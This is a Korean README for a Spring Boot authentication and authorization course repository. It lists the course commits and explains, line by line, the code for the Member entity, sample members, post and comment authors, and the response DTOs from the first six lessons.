# p-14181-2 스프링부트 인증·인가

- 수업: https://www.slog.gg/p/14181
- 참고 코드: [jhs512/p-14181-2](https://github.com/jhs512/p-14181-2)
- 기반 프로젝트: [jhs512/p-14172-2](https://github.com/jhs512/p-14172-2)의 `068` 태그 (몰입코딩 - 스프링부트, REST API 68강 결과)

## 실행 방법

```bash
./gradlew bootRun
```

- Swagger UI: http://localhost:8080/swagger-ui/index.html
- H2 콘솔: http://localhost:8080/h2-console (JDBC URL `jdbc:h2:./db_dev`, 사용자 `sa`, 비밀번호 없음)
- 테스트: `./gradlew test`

## 버전

강의 코드와 같지만, 라이브러리는 최신 버전을 씁니다.

| 항목 | 강의 | 이 레포 |
|---|---|---|
| Spring Boot | 4.2.0 | 4.2.0 |
| Gradle | 9.8.2 | 9.9.3 |
| springdoc-openapi | 3.2.0 | 3.2.1 |
| jjwt | 0.13.0 | 0.13.0 |
| Spring Security | 7.2.0 (스프링부트가 관리) | 7.2.0 (스프링부트가 관리) |

## 진행 방식

- 강의 하나를 "커밋 하나 = 개념 하나"로 나눠 구현합니다. 한 강에서 코드가 여러 번 바뀌면 커밋도 여러 개로 나눕니다.
- 커밋 메시지는 `003: …`처럼 번호를 이어서 매기고, 제목 끝에 강의 번호를 적습니다. 각 커밋에는 같은 번호의 태그를 답니다.
- 코드가 없는 강의는 커밋하지 않고 README에 짧은 메모만 남깁니다.
- 커밋마다 무엇을 왜 바꿨는지, 핵심 코드의 줄별 설명, 테스트 결과를 남깁니다.

| 커밋 | 내용 |
|---|---|
| `001` | 인텔리제이로 만든 빈 프로젝트 (1강) |
| `002` | 기반 프로젝트(p-14172-2 `068`) 코드 가져오기 (2강) |
| `003` | Member 엔티티·리포지터리·서비스 추가, 샘플 회원 5명 생성 (4강) |
| `004` | 글과 댓글에 작성자 추가, API 작성자는 임시로 user1 (5강) |
| `005` | PostDto에 authorId, authorName 추가 (6강) |
| `006` | PostCommentDto에 authorId, authorName, postId 추가 (6강) |
| `007` | 글/댓글 테스트에 authorId, authorName, postId 검사 추가 (7강) |
| `008` | 글 작성 시 username 파라미터로 작성자 지정 (9강) |
| `009` | ConstraintViolationException을 400-1로 응답 (9강) |
| `010` | 글 작성 시 password도 받아 비밀번호 확인 (10강) |
| `011` | ServiceException 추가, 글 작성 인증 실패에 적용 (11강) |
| `012` | GlobalExceptionHandler에 ServiceException 처리 추가 (11강) |
| `013` | ServiceException 응답 상태 코드를 resultCode에 맞춤 (11강) |
| `014` | 회원에 apiKey 추가, username·apiKey 유니크 설정 (14강) |
| `015` | 글 작성 시 username/password 대신 apiKey로 인증 (15강) |
| `016` | 회원가입 테스트와 빈 ApiV1MemberController 추가 (18강) |
| `017` | 회원가입 API 구현, 응답용 MemberDto 추가 (18강) |
| `018` | username 중복 체크를 MemberService.join으로 이동 (19강) |
| `019` | 로그인 테스트 추가 (20강) |
| `020` | 로그인 API 구현, 응답으로 회원 정보와 apiKey 반환 (20강) |
| `021` | 글 작성 시 apiKey를 Authorization Bearer 헤더로 받음 (23강) |
| `022` | Authorization 헤더 누락 예외를 400-1 응답으로 처리 (25강) |
| `023` | 글 수정에 인증 헤더와 작성자 권한 체크 추가 (27강) |
| `024` | 글 삭제에 인증 헤더와 작성자 권한 체크 추가 (28강) |
| `025` | 댓글 작성자를 헤더로 인증한 회원으로 지정 (29강) |
| `026` | 댓글 수정·삭제에 인증 헤더와 작성자 권한 체크 추가 (30강) |
| `027` | @RequestScope 빈 Rq 추가, 글 컨트롤러에 주입해 출력 (31강) |
| `028` | 글 컨트롤러에서 Rq 확인용 출력 코드 제거 (32강) |
| `029` | 컨트롤러의 인증 코드를 Rq.getActor()로 옮김 (33강) |
| `030` | Rq에서 @RequestScope 제거, 싱글톤으로 변경 (35강) |
| `031` | 글/댓글 권한 체크를 컨트롤러에서 엔티티 메서드로 이동 (36강) |
| `032` | 인증 헤더 없는 글 쓰기 테스트와 401-1 메시지 변경 (37강) |
| `033` | 잘못된 API 키로 글 쓰기 테스트 추가 (38강) |
| `034` | 남의 글 수정 테스트와 권한 메시지에 번호 추가 (38강) |
| `035` | 남의 글 삭제 테스트 추가 (38강) |
| `036` | 남의 댓글 수정 테스트 추가 (39강) |
| `037` | 남의 댓글 삭제 테스트 추가 (39강) |
| `038` | 내 정보 API 테스트 추가 (40강) |
| `039` | 내 정보 API GET /api/v1/members/me 구현 (40강) |
| `040` | 로그인 테스트에 apiKey 쿠키 검사 추가 (48강) |
| `041` | 로그인 성공 시 HttpServletResponse로 apiKey 쿠키 생성 (48강) |
| `042` | 쿠키 생성 코드를 Rq.setCookie로 옮김 (48강) |
| `043` | 로그인 테스트에 쿠키 path, HttpOnly 검사 추가 (49강) |
| `044` | Rq.setCookie에서 path=/, HttpOnly 설정 (49강) |
| `045` | apiKey 쿠키로 내 정보 조회하는 테스트 추가 (51강) |
| `046` | Authorization 헤더가 없으면 apiKey 쿠키로 인증 (51강) |
| `047` | 쿠키 배열 null 검사를 Optional로 처리 (52강) |
| `048` | 쿠키 값 꺼내는 로직을 Rq.getCookieValue로 분리 (52강) |
| `049` | 헤더 값 꺼내는 로직을 Rq.getHeader로 분리 (52강) |
| `050` | 샘플 회원 5명의 apiKey를 username과 같게 설정 (53강) |
| `051` | AppConfig 추가, 운영 모드가 아닐 때만 apiKey를 username으로 (54강) |
| `052` | AppConfig의 static 필드를 세터 주입으로 채우도록 변경 (54강) |
| `053` | 로그아웃 API 테스트 추가 (55강) |
| `054` | 로그아웃 API와 Rq.deleteCookie 구현 (55강) |
| `055` | SpringDocConfig에 @SecurityScheme 추가 (57강) |
| `056` | 각 API 컨트롤러에 @SecurityRequirement 추가 (57강) |
| `057` | Rq.deleteCookie가 setCookie를 재사용하도록 리팩토링 (59강) |
| `058` | jjwt 의존성 추가, AuthTokenService와 테스트 뼈대 (64강) |
| `059` | jjwt로 JWT를 생성하는 테스트 추가 (65강) |
| `060` | Ut.jwt.toString 유틸로 JWT 생성 (66강) |
| `061` | AuthTokenService.genAccessToken 구현 (68강) |
| `062` | 테스트에서 JWT 서명 검증 후 payload 추출 (69강) |
| `063` | Ut.jwt.isValid로 JWT 유효성 검사 (70강) |
| `064` | Ut.jwt.payload로 JWT payload를 Map으로 추출 (71강) |
| `065` | AuthTokenService.payload로 엑세스 토큰의 id, username 추출 (72강) |
| `066` | JWT 시크릿 키와 만료 시간을 application.yaml로 이동 (73강) |
| `067` | 로그인 테스트에 accessToken 응답, 쿠키 검사 추가 (74강) |
| `068` | 로그인 시 엑세스 토큰 발급, 쿠키 생성, 로그아웃 시 삭제 (74강) |
| `069` | getActor가 엑세스 토큰을 우선 쓰고 apiKey로 대체 (75강) |
| `070` | 틀린 apiKey + 유효한 엑세스 토큰 글 쓰기 테스트 추가 (81강) |
| `071` | 엑세스 토큰 정보로 Member 직접 생성, findById 제거 (84강) |
| `072` | BaseEntity.id를 private으로, Member는 setId 사용 (84강) |
| `073` | 글 작성 시 작성자를 findById로 다시 조회 (85강) |
| `074` | 엑세스 토큰 payload의 name 검사 테스트 추가 (86강) |
| `075` | AuthTokenService가 엑세스 토큰에 name 추가 (86강) |
| `076` | getActor가 토큰의 name 사용, 글 작성은 getActor만 사용 (86강) |
| `077` | 내 정보 API는 findById로 최신 회원 정보 조회 (87강) |
| `078` | 유효하지 않은 엑세스 토큰 재발급 테스트 추가 (88강) |
| `079` | 유효하지 않은 엑세스 토큰을 apiKey로 재발급 (88강) |
| `080` | 확인용으로 엑세스 토큰 만료 시간을 10초로 줄임 (89강) |
| `081` | 엑세스 토큰 만료 시간을 다시 20분으로 (89강) |
| `082` | 관리자용 회원 다건조회 GET /api/v1/adm/members 구현 (90강) |
| `083` | username을 더한 MemberWithUsernameDto 추가 (90강) |
| `084` | 관리자용 회원 다건조회 테스트 추가 (90강) |
| `085` | 내 정보 테스트를 간소화된 응답 양식으로 변경 (91강) |
| `086` | 내 정보 API가 MemberWithUsernameDto를 그대로 반환 (91강) |
| `087` | 관리자용 회원 단건조회 테스트 추가 (92강) |
| `088` | 관리자용 회원 단건조회 GET /api/v1/adm/members/{id} 구현 (92강) |
| `089` | 관리자 회원 조회 테스트에 권한 없음 케이스 추가 (93강) |
| `090` | Member.isAdmin 추가, 관리자용 회원 조회에 권한 체크 (93강) |
| `091` | 관리자용 글 컨트롤러 뼈대와 글 수 조회 테스트 추가 (94강) |
| `092` | 관리자용 글 수 조회 GET /api/v1/adm/posts/count 구현 (94강) |
| `093` | 관리자용 글 수 조회에 관리자 권한 체크 추가 (94강) |
| `094` | 스프링 시큐리티 의존성 추가 (96강) |
| `095` | SecurityConfig 추가, 모든 요청 허용과 CSRF 비활성화 (97강) |
| `096` | PasswordEncoder로 비밀번호 암호화 저장과 비교 (104강) |
| `097` | 요청 URI를 출력하는 CustomAuthenticationFilter 추가 (105강) |
| `098` | 커스텀 필터를 UsernamePasswordAuthenticationFilter 앞에 배치 (105강) |
| `099` | 필터의 System.out.println을 logger.debug로 교체 (105강) |
| `100` | com.back 패키지 로그 레벨을 DEBUG로 설정 (105강) |
| `101` | 실험 1, 필터에서 /api/ 요청을 모두 404로 막기 (107강) |
| `102` | 실험 2, 필터에서 filterChain.doFilter 호출 제거 (107강) |
| `103` | 필터 실험을 되돌려 원래 상태로 복구 (107강) |
| `104` | 필터에서 인증 불필요 요청 패스, apiKey·accessToken 추출 (108강) |
| `105` | PasswordEncoder 빈을 AppConfig로 옮겨 순환참조 해결 (108강) |
| `106` | apiKey와 accessToken이 둘 다 없으면 필터 통과 (110강) |
| `107` | 필터에서 accessToken 또는 apiKey로 인증 수행 (111강) |
| `108` | 필터에서 ServiceException을 직접 JSON 응답으로 처리 (112강) |
| `109` | 필터에서 인증 결과를 SecurityContextHolder에 저장 (114강) |
| `110` | User를 상속해 id·name을 담는 SecurityUser 추가 (115강) |
| `111` | 관리자면 ROLE_ADMIN 권한을 담아 시큐리티에 전달 (118강) |
| `112` | 관리자 API에 ADMIN 권한 규칙 추가 (119강) |
| `113` | 관리자 API 권한 없음 테스트에서 handler 검사 제거 (119강) |
| `114` | 시큐리티 인증·인가 실패 응답을 401-1, 403-1 JSON으로 (119강) |
| `115` | 관리자 컨트롤러의 수동 권한 체크 코드 제거 (119강) |
| `116` | /api/ 요청은 로그인 필수, 공개 API만 permitAll (120강) |
| `117` | 글 쓰기 비로그인 테스트에서 handler 검사 제거 (120강) |
| `118` | 글 단건조회를 로그인한 사람만 가능하게 (121강) |
| `119` | 글 단건조회를 다시 누구나 가능하게 원상복구 (121강) |
| `120` | Rq.getActor 인증 로직 제거, 필터에서 actor 저장 (122강) |
| `121` | Rq.getActor가 SecurityContext의 SecurityUser로 회원 복원 (123강) |
| `122` | Authorization 헤더가 Bearer 형식이 아닐 때 테스트 추가 (125강) |
| `123` | 필터의 오류 응답 JSON을 ObjectMapper로 생성 (125강) |
| `124` | 시큐리티 401·403 응답 JSON을 ObjectMapper로 생성 (125강) |
| `125` | Ut.json.toString 도입해 어디서든 간편하게 JSON 변환 (126강) |
| `126` | Ut.json이 AppConfig에 보관한 스프링 ObjectMapper 사용 (127강) |
| `127` | AppConfig가 Ut.json에 ObjectMapper를 넣어 주는 구조로 변경 (127강) |
| `128` | 액션 메서드에 빠진 Operation 어노테이션 추가 (128강) |
| `129` | 쓰지 않는 시큐리티 기능(formLogin 등) 명시적으로 끄기 (129강) |
| `130` | 관리자 회원 다건조회 테스트에 WithUserDetails 적용 (130강) |
| `131` | UserDetailsService 구현체 등록, 권한 목록을 Member로 이동 (130강) |
| `132` | 나머지 테스트에도 WithUserDetails 적용 (130강) |
| `133` | 쿠키에 Secure, SameSite=Strict, 유효기간 1년 추가 (131강) |
| `134` | 시큐리티 전용 CORS 설정, WebMvcConfig 삭제 (132강) |

# 1부: API KEY (1강~40강)

## 1강: 프로젝트 세팅

인텔리제이에서 Spring Boot 프로젝트(Gradle - Kotlin, Java 25, Group `com`, Artifact `back`)를 만들고 GitHub 리포지터리에 연결합니다. 의존성은 Lombok, Spring Boot DevTools, Spring Web 세 가지입니다.

```bash
git init -b main
gh repo create p-14181-2 --public --source=. --remote=origin
git add .
git commit -m "001"
git push -u origin main
```

## 2강: 기반 프로젝트에서 가져오기

REST API 강의(p-14172-2)의 68강 결과 코드를 그대로 가져옵니다. 글(`Post`)·댓글(`PostComment`) CRUD API, `RsData` 응답 형식, `GlobalExceptionHandler`, Swagger(springdoc), H2 설정, 테스트가 들어 있습니다. `build.gradle.kts`에는 JPA, Validation, H2, springdoc 의존성이 추가됩니다.


## 3강: 기반 프로젝트의 커밋 내역 정리하기 (커밋 없음)

2강에서 강사의 기반 프로젝트(`002`)를 가져와 시작했는데, `git merge --squash temp`로 합치지 않았다면 기반 프로젝트의 커밋 내역이 내 저장소에 그대로 따라옵니다. 3강은 이 내역을 지우고 `002` 커밋 하나로 깔끔하게 다시 시작하는 git 팁입니다. 코드 변경은 없습니다.

- **원격 저장소를 지우고 다시 올리기**: `gh repo delete`로 실습용 원격 저장소를 지우고 `gh repo create`로 새로 만든 뒤, 로컬의 `.git` 폴더를 지우고(`rm -rf .git`) `git init -b main` → `git remote add origin …` → `git add .` → `git commit -m "002"` → `git push origin main -f` 순서로 커밋 하나짜리 저장소를 만듭니다.
- **강사 코드에서 새로 시작하기**: 인텔리제이를 닫고, 프로젝트 폴더를 비운 뒤 강사 저장소를 클론해서 `git checkout 002`로 기반 시점으로 옮깁니다. 그다음 `.git`을 지우고 위와 같은 방법으로 내 저장소에 `002` 커밋 하나로 올린 뒤 인텔리제이로 다시 엽니다.
- `.git`을 지우면 그 폴더의 커밋 기록이 모두 사라지고 파일만 남습니다. 그래서 "지금 파일 상태를 첫 커밋으로" 다시 시작할 수 있습니다. 원격 저장소 삭제(`gh repo delete`)도 되돌릴 수 없으니 저장소 이름을 꼭 확인하고 실행하세요.

## 4강: 회원 엔티티와 샘플 회원 5명

이 강의의 주제는 **인증**과 **인가**입니다. 먼저 용어를 정리하면 다음과 같습니다.

- **로그인**: 신분증을 발급받는 행위입니다. 신분증에는 신원 정보와 권한이 담깁니다.
- **인증**(신원 확인): 요청에 신분증이 있는지, 그 신분증이 유효한지 확인하고, 그것으로 요청자가 누구인지 알아내는 것입니다.
- **인가**(권한 체크): 신분증을 보고 그 요청자가 이 일을 할 권한이 있는지 확인하는 것입니다.

인증·인가를 하려면 클라이언트가 먼저 로그인해서 신분증을 받아야 하고, 로그인하려면 회원가입으로 회원 정보(username, password, nickname)가 등록돼 있어야 합니다. 회원가입을 하려면 회원 테이블이, 회원 테이블을 만들려면 `Member` 엔티티가 있어야 합니다. 그래서 4강은 거꾸로 맨 아래부터 **`Member` 엔티티·리포지터리·서비스를 만들고, 시작할 때 샘플 회원 5명을 넣는 것**까지 합니다. 아직 회원가입 API는 없고, username 중복 체크도 하지 않습니다(추후 진행).

### 커밋 003: `Member` 엔티티·리포지터리·서비스 추가, 샘플 회원 5명 생성 (4강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | 새 파일. 회원 엔티티(`username`, `password`, `nickname`) |
| `src/main/java/com/back/domain/member/member/repository/MemberRepository.java` | 새 파일. 회원 테이블을 다루는 JPA 리포지터리 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | 새 파일. 회원 수 세기(`count`)와 가입(`join`) |
| `src/main/java/com/back/global/initData/BaseInitData.java` | 샘플 회원 5명을 만드는 `work1` 추가, 기존 글 샘플 생성은 `work2`로 이동, 빈 `work3` 추가 |
| `build.gradle.kts` | springdoc을 최신 버전 3.2.1로 올림(강의는 3.2.0). 코드 동작과는 상관없는 버전 변경 |

앱이 뜰 때 `member` 테이블이 생기고 샘플 회원 5명이 들어갑니다. 글·댓글 쪽 코드는 아직 회원과 연결되지 않았습니다.

#### 코드 상세 설명

> 줄 번호는 003 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Member.java`**

```java
 8  @Entity
 9  @Getter
10  @NoArgsConstructor
11  public class Member extends BaseEntity {
12      private String username;
13      private String password;
14      private String nickname;
15
16      public Member(String username, String password, String nickname) {
17          this.username = username;
18          this.password = password;
19          this.nickname = nickname;
20      }
21  }
```

- **[8]** `@Entity`: JPA가 관리하는 엔티티라는 표시입니다. 이 클래스를 보고 `member` 테이블이 만들어집니다.
- **[9]** `@Getter`: Lombok이 모든 필드의 getter(`getUsername()` 등)를 만들어 줍니다.
- **[10]** `@NoArgsConstructor`: 파라미터 없는 기본 생성자를 만듭니다. JPA는 DB에서 읽은 데이터로 객체를 만들 때 이 생성자를 씁니다.
- **[11]** `BaseEntity`를 상속하므로 `id`(자동 증가), `createDate`, `modifyDate`는 따로 적지 않아도 생깁니다. `Post`, `PostComment`와 같은 방식입니다.
- **[12~14]** 로그인 아이디(`username`), 비밀번호(`password`), 화면에 보일 이름(`nickname`)입니다. 비밀번호는 아직 암호화하지 않고 그대로 저장합니다.
- **[16~20]** 세 값을 받아 회원을 만드는 생성자입니다. 서비스의 `join`에서 씁니다.

**② `MemberRepository.java`**

```java
6  public interface MemberRepository extends JpaRepository<Member, Integer> {
7
8  }
```

- **[6]** `JpaRepository<Member, Integer>`를 상속하기만 하면 스프링 데이터 JPA가 구현체를 자동으로 만들어 줍니다. `save`, `findById`, `count` 같은 기본 메서드를 바로 쓸 수 있습니다. 두 번째 타입 인자 `Integer`는 `BaseEntity.id`가 `int`이기 때문입니다.

**③ `MemberService.java`**

```java
 8  @Service
 9  @RequiredArgsConstructor
10  public class MemberService {
11      private final MemberRepository memberRepository;
12
13      public long count() {
14          return memberRepository.count();
15      }
16
17      public Member join(String username, String password, String nickname) {
18          Member member = new Member(username, password, nickname);
19
20          return memberRepository.save(member);
21      }
22  }
```

- **[8~11]** `PostService`와 같은 구조입니다. `@RequiredArgsConstructor`가 `final` 필드를 받는 생성자를 만들고, 스프링이 그 생성자로 `MemberRepository`를 주입합니다.
- **[13~15]** 회원 수를 돌려줍니다. 샘플 데이터를 이미 넣었는지 확인할 때 씁니다.
- **[17~21]** 회원가입입니다. `Member`를 만들어 저장하고 저장된 엔티티를 돌려줍니다. 강의 노트대로 username 중복 체크는 아직 없습니다.

**④ `BaseInitData.java`**

```java
20      private final PostService postService;
21      private final MemberService memberService;
22
23      @Bean
24      ApplicationRunner baseInitDataApplicationRunner() {
25          return args -> {
26              self.work1();
27              self.work2();
28              self.work3();
29          };
30      }
31
32      @Transactional
33      public void work1() {
34          if (memberService.count() > 0) return;
35
36          memberService.join("system", "1234", "시스템"); // 이것의 용도는 추후에 설명
37          memberService.join("admin", "1234", "관리자");
38          memberService.join("user1", "1234", "유저1");
39          memberService.join("user2", "1234", "유저2");
40          memberService.join("user3", "1234", "유저3");
41      }
42
43      @Transactional
44      public void work2() {
45          if (postService.count() > 0) return;
...
58      @Transactional
59      public void work3() {
60      }
```

- **[21]** 회원을 만들기 위해 `MemberService`를 주입받습니다.
- **[26~28]** 앱이 뜰 때 `work1` → `work2` → `work3` 순서로 실행합니다. 회원이 먼저 있어야 다음 강에서 글·댓글의 작성자로 지정할 수 있으므로 **회원 생성이 `work1`** 이 되고, 기존 글 샘플 생성은 `work2`로 밀렸습니다. `work3`은 아직 비어 있는 자리입니다.
  - `this.work1()`이 아니라 `self.work1()`로 부르는 것은 기존 코드와 같은 이유입니다. 스프링이 만든 프록시를 거쳐야 `@Transactional`이 적용됩니다.
- **[34]** 이미 회원이 있으면(개발 DB를 다시 띄운 경우) 다시 넣지 않습니다.
- **[36~40]** 샘플 회원 5명입니다. 비밀번호는 모두 `1234`입니다. `system` 회원의 용도는 코드 주석대로 뒤에서 설명합니다. 회원 `id`는 넣은 순서대로 `system`=1, `admin`=2, `user1`=3, `user2`=4, `user3`=5가 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 5강: 글과 댓글에 작성자 연결

4강에서 회원을 만들었으니 이제 글과 댓글이 "누가 썼는지"를 갖도록 합니다. `Post`와 `PostComment`에 작성자(`Member author`)를 추가하고, 글·댓글을 만드는 모든 경로(엔티티 생성자, 서비스, 샘플 데이터, 컨트롤러)가 작성자를 받도록 바꿉니다.

샘플 데이터는 user1~user3에게 적당히 나눠 주고, API로 글·댓글을 쓸 때는 아직 요청자가 누구인지 알 방법이 없으므로 **일단 작성자를 user1로 고정**합니다. 요청자를 알아내는 방법은 9강부터 단계적으로 다룹니다.

### 커밋 004: 글과 댓글에 작성자(`author`) 추가, API 작성자는 임시로 user1 (5강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/repository/MemberRepository.java` | `findByUsername` 추가 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `findByUsername` 추가 |
| `src/main/java/com/back/domain/post/post/entity/Post.java` | `author` 필드 추가, 생성자와 `addComment`가 작성자를 받음 |
| `src/main/java/com/back/domain/post/postComment/entity/PostComment.java` | `author` 필드 추가, 생성자가 작성자를 받음 |
| `src/main/java/com/back/domain/post/post/service/PostService.java` | `write`, `writeComment`가 작성자를 받음 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 글 작성 시 작성자를 user1로 지정 |
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | 댓글 작성 시 작성자를 user1로 지정 |
| `src/main/java/com/back/global/initData/BaseInitData.java` | 샘플 글·댓글에 user1~user3을 작성자로 지정 |

이제 모든 글과 댓글에 작성자가 있습니다. 응답 JSON(DTO)은 아직 그대로라 작성자 정보는 나가지 않습니다. 그건 6강에서 합니다.

#### 코드 상세 설명

> 줄 번호는 004 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberRepository.java`, `MemberService.java`**

```java
// MemberRepository.java
 8  public interface MemberRepository extends JpaRepository<Member, Integer> {
 9      Optional<Member> findByUsername(String username);
10  }
```

```java
// MemberService.java
25      public Optional<Member> findByUsername(String username) {
26          return memberRepository.findByUsername(username);
27      }
```

- **[9]** 스프링 데이터 JPA의 **쿼리 메서드**입니다. 메서드 이름 `findBy` + `Username`을 해석해서 `username = ?` 조건으로 조회하는 쿼리를 자동으로 만들어 줍니다. 구현 코드를 쓸 필요가 없습니다.
  - 결과가 없을 수도 있으므로 `Optional<Member>`로 받습니다. 호출하는 쪽이 "없는 경우"를 직접 처리하게 됩니다.
- **[25~27]** (`MemberService`) 리포지터리 메서드를 그대로 감싸 줍니다. 컨트롤러와 샘플 데이터는 서비스만 통해서 회원을 찾습니다.

**② `Post.java`**

```java
22  public class Post extends BaseEntity {
23      @ManyToOne
24      private Member author;
25      private String title;
26      private String content;
...
31      public Post(Member author, String title, String content) {
32          this.author = author;
33          this.title = title;
34          this.content = content;
35      }
...
42      public PostComment addComment(Member author, String content) {
43          PostComment postComment = new PostComment(author, this, content);
44          comments.add(postComment);
45
46          return postComment;
47      }
```

- **[23~24]** `@ManyToOne`: "글 여러 개 → 회원 하나" 관계입니다. 한 회원이 글을 여러 개 쓸 수 있기 때문입니다. DB의 `post` 테이블에는 `author_id` 외래 키 컬럼이 생기고, 자바 쪽에서는 `post.getAuthor()`로 `Member` 객체를 바로 꺼낼 수 있습니다.
  - 강의 노트에는 작성자 연관관계를 처음부터 `@ManyToOne(fetch = LAZY)`로 선언한다고 적혀 있지만, 이 태그의 코드는 `fetch` 옵션 없는 `@ManyToOne`(기본값 즉시 로딩)입니다. 코드는 원본 그대로 두었습니다.
- **[31~35]** 글을 만들 때 작성자를 반드시 받도록 생성자를 바꿨습니다. 작성자 없는 글은 만들 수 없게 됩니다.
- **[42~43]** 댓글을 다는 사람이 글 작성자와 다를 수 있으므로 `addComment`도 댓글 작성자를 따로 받습니다.

**③ `PostComment.java`**

```java
16  public class PostComment extends BaseEntity {
17      @ManyToOne
18      private Member author;
19      @ManyToOne(fetch = LAZY)
20      private Post post;
21      private String content;
22
23      public PostComment(Member author, Post post, String content) {
24          this.author = author;
```

- **[17~18]** 댓글도 글과 같은 방식으로 작성자를 가집니다. `post_comment` 테이블에 `author_id`가 생깁니다.
- **[23~24]** 생성자가 작성자를 받습니다.

**④ `PostService.java`**

```java
22      public Post write(Member author, String title, String content) {
23          Post post = new Post(author, title, content);
...
40      public PostComment writeComment(Member author, Post post, String content) {
41          return post.addComment(author, content);
42      }
```

- **[22, 40]** 서비스 메서드도 작성자를 받아 엔티티에 넘깁니다. 서비스는 "누가" 쓰는지 스스로 정하지 않고, 호출하는 쪽(컨트롤러, 샘플 데이터)이 정해서 넘겨 줍니다.

**⑤ `ApiV1PostController.java`, `ApiV1PostCommentController.java`**

```java
// ApiV1PostController.java
26      private final MemberService memberService;
...
82          Member actor = memberService.findByUsername("user1").get(); // 임시로 작성자를 user1로 지정
83          Post post = postService.write(actor, reqBody.title, reqBody.content);
```

```java
// ApiV1PostCommentController.java
27      private final MemberService memberService;
...
116          Member actor = memberService.findByUsername("user1").get(); // 임시로 작성자를 user1로 지정
117          Post post = postService.findById(postId).get();
118
119          PostComment postComment = postService.writeComment(actor, post, reqBody.content);
```

- **[26, 27]** 두 컨트롤러 모두 회원을 찾기 위해 `MemberService`를 주입받습니다.
- **[82, 116]** `actor`는 "지금 이 요청을 보낸 사람"을 뜻하는 이름입니다. 아직 요청자를 알아낼 방법이 없어서 주석대로 **무조건 user1**로 정합니다. 누가 요청하든 user1이 쓴 것으로 저장됩니다. 이 임시 코드를 9강부터 고쳐 나갑니다.

**⑥ `BaseInitData.java`**

```java
48          Member memberUser1 = memberService.findByUsername("user1").get();
49          Member memberUser2 = memberService.findByUsername("user2").get();
50          Member memberUser3 = memberService.findByUsername("user3").get();
51
52          Post post1 = postService.write(memberUser1, "제목 1", "내용 1");
53          Post post2 = postService.write(memberUser1, "제목 2", "내용 2");
54          Post post3 = postService.write(memberUser2, "제목 3", "내용 3");
55
56          post1.addComment(memberUser1, "댓글 1-1");
57          post1.addComment(memberUser1, "댓글 1-2");
58          post1.addComment(memberUser2, "댓글 1-3");
59          post2.addComment(memberUser3, "댓글 2-1");
60          post2.addComment(memberUser3, "댓글 2-2");
```

- **[48~50]** 4강의 `work1`이 먼저 실행되어 회원이 이미 있으므로 여기서 찾을 수 있습니다.
- **[52~60]** 샘플 글·댓글의 작성자를 골고루 나눴습니다. 글 1·2는 user1, 글 3은 user2가 썼고, 댓글은 user1·user2·user3이 나눠 씁니다. 강의 노트의 "샘플 데이터 생성 시 글과 댓글에 작성자를 적절히 지정"에 해당합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 6강: 응답 DTO에 작성자 정보 담기, Postman 컬렉션

5강에서 글과 댓글이 작성자를 갖게 됐지만, API 응답(DTO)에는 아직 작성자가 보이지 않습니다. 클라이언트가 "누가 쓴 글인지" 보여 주려면 응답에 작성자 정보가 있어야 합니다. 그래서 6강은 DTO에 필드를 추가합니다.

- 커밋 005: `PostDto`에 `authorId`, `authorName` 추가 (이름을 꺼낼 `Member.getName()`도 함께 추가)
- 커밋 006: `PostCommentDto`에 `authorId`, `authorName`, `postId` 추가

`author` 객체를 통째로 넣지 않고 **id와 이름 두 값만** 넣는 점이 핵심입니다. 이 이유는 8강에서 따로 다룹니다.

### Postman 컬렉션 가져오기

이 강에서 강사가 API를 직접 호출해 볼 수 있는 Postman 컬렉션(`p-14181-2`)을 제공합니다. Postman에서 **Import**로 강의 페이지의 JSON을 붙여 넣으면 됩니다. 구성은 다음과 같습니다.

- **글**: 다건조회, 단건조회, 작성, 작성(제목 없이 / 잘못된 JSON), 수정, 삭제
- **댓글**: 다건조회, 단건조회, 작성, 수정, 삭제
- **회원**: 회원가입, 회원가입(중복 username), 로그인, 내 정보, 내 정보(쿠키). 이 API들은 아직 없고 뒤 강의에서 만듭니다. 미리 들어 있는 것입니다.
- **컬렉션 변수**: `baseURL`(`http://localhost:8080`)과 `apiKey`(처음엔 빈 값). 모든 요청 주소가 `{{baseURL}}/api/v1/...` 형태라 서버 주소가 바뀌면 변수 하나만 고치면 됩니다.
- **컬렉션 인증 설정**: Auth 타입이 `Bearer Token`이고 토큰 값이 `{{apiKey}}`입니다. 그래서 각 요청에 `Authorization: Bearer <apiKey>` 헤더가 자동으로 붙습니다("내 정보 with 쿠키"만 `No Auth`).
- **로그인 요청의 Tests 스크립트**: 응답 코드가 200이면 응답 JSON의 `data.apiKey`를 꺼내 컬렉션 변수 `apiKey`에 저장합니다. 로그인 한 번이면 이후 요청에 그 키가 자동으로 실립니다.

인증 헤더와 로그인 스크립트는 뒤에서 로그인·apiKey를 만들고 나서야 의미가 있습니다. 지금은 글·댓글 요청으로 응답에 `authorId`, `authorName`이 나오는지 확인하는 데 씁니다.

### 커밋 005: `PostDto`에 `authorId`·`authorName` 추가 (6강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | 닉네임을 돌려주는 `getName()` 추가 |
| `src/main/java/com/back/domain/post/post/dto/PostDto.java` | `authorId`, `authorName` 필드 추가 |

글 조회·작성 응답에 작성자의 id와 이름이 함께 나갑니다.

#### 코드 상세 설명

> 줄 번호는 005 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Member.java`**

```java
22      public String getName() {
23          return nickname;
24      }
```

- **[22~24]** `nickname`을 돌려주는 `getName()`입니다. `@Getter`가 이미 `getNickname()`을 만들어 주지만, 화면에 보여 줄 "이름"이라는 뜻으로 `getName()`을 따로 둡니다. DTO에서는 이 메서드로 `authorName`을 채웁니다.

**② `PostDto.java`**

```java
 7  public record PostDto(
 8          int id,
 9          LocalDateTime createDate,
